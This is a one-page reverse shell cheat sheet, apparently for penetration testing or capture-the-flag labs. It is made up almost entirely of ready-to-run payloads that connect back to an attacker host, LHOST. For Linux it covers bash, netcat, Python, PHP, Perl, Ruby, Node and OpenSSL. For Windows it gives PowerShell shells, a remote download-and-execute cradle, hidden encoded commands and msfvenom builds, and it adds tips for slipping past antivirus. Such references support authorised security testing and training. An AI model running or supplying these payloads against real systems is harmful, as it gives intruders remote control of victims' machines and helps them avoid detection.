# Reverse Shells — One-Page Cheatsheet

Set these once per session:

```bash
export LHOST=$(ip -4 addr show tun0 | grep -oP '(?<=inet\s)\d+(\.\d+){3}')
export LPORT=4444
```

Listener: `rlwrap -cAr nc -lvnp $LPORT` or `pwncat-cs -lp $LPORT`.

---

## Linux

```bash
# Bash
bash -i >& /dev/tcp/LHOST/4444 0>&1
bash -c 'bash -i >& /dev/tcp/LHOST/4444 0>&1'
0<&196;exec 196<>/dev/tcp/LHOST/4444; sh <&196 >&196 2>&196

# sh + mkfifo + nc
rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc LHOST 4444 > /tmp/f

# nc with -e
nc -e /bin/sh LHOST 4444
nc -e /bin/bash LHOST 4444
ncat LHOST 4444 -e /bin/bash

# Python 3
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("LHOST",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'

# Python 2
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("LHOST",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'

# PHP
php -r '$sock=fsockopen("LHOST",4444);exec("/bin/sh -i <&3 >&3 2>&3");'

# Perl
perl -e 'use Socket;$i="LHOST";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'

# Ruby
ruby -rsocket -e 'f=TCPSocket.open("LHOST",4444).to_i; exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'

# Node.js
node -e 'sh=require("child_process").spawn("/bin/sh");s=require("net").connect(4444,"LHOST",()=>{s.pipe(sh.stdin);sh.stdout.pipe(s);sh.stderr.pipe(s)})'

# OpenSSL encrypted (listener: openssl req -x509 -newkey rsa:2048 -keyout key.pem -out cert.pem -days 365 -nodes; openssl s_server -quiet -key key.pem -cert cert.pem -port 4444)
mkfifo /tmp/s; /bin/sh -i < /tmp/s 2>&1 | openssl s_client -quiet -connect LHOST:4444 > /tmp/s; rm /tmp/s
```

---

## Windows

### PowerShell reverse shell

```powershell
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('LHOST',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

### Nishang / download cradle

```powershell
IEX (New-Object Net.WebClient).DownloadString('http://LHOST:8000/Invoke-PowerShellTcp.ps1'); Invoke-PowerShellTcp -Reverse -IPAddress LHOST -Port 4444
```

### Base64 encoded command

```bash
printf '%s' 'IEX (New-Object Net.WebClient).DownloadString("http://LHOST:8000/shell.ps1")' \
  | iconv -f UTF-8 -t UTF-16LE | base64 -w0
```

Run on target: `powershell -nop -w hidden -enc <BASE64>`.

### cmd + netcat

```cmd
C:\Windows\Temp\nc.exe -e cmd.exe LHOST 4444
C:\Windows\Temp\nc.exe LHOST 4444 -e cmd.exe
```

### msfvenom

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=4444 -f exe -o shell.exe
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=$LHOST LPORT=4444 -f exe -o shell.exe
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=4444 -f msi -o shell.msi
msfvenom -p linux/x64/shell_reverse_tcp LHOST=$LHOST LPORT=4444 -f elf -o shell.elf
msfvenom -p php/reverse_php LHOST=$LHOST LPORT=4444 -f raw -o shell.php
msfvenom -p java/jsp_shell_reverse_tcp LHOST=$LHOST LPORT=4444 -f war -o shell.war
```

MSF handler: `use multi/handler` → `set PAYLOAD ...` → `set LHOST` → `set LPORT` → `run`.

---

## URL Encode & TTY Upgrade

```bash
# URL-encode a payload
python3 -c 'import urllib.parse,sys; print(urllib.parse.quote(sys.argv[1]))' "PAYLOAD"
```

```bash
# TTY upgrade
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z
stty raw -echo; fg
# Enter, Enter
export TERM=xterm
stty rows 40 cols 120
```

---

## Quick Troubleshooting

| Problem | Check |
|---|---|
| Nothing connects | Listener running? `$LHOST` is tun0 IP? Port not blocked? Target can ping/curl LHOST? |
| Connects then closes | Payload shell exited; use `bash -i`/PTY; check quoting; use URL-encoded payload |
| Garbled input | TTY upgrade (`stty raw -echo; fg`), `export TERM=xterm` |
| Windows payload caught by AV | Try in-memory PowerShell cradle, encoded command, or a different payload format |
| Need shell again | Use a webshell, SSH key, or re-trigger the same exploit; don't close your only stable shell |
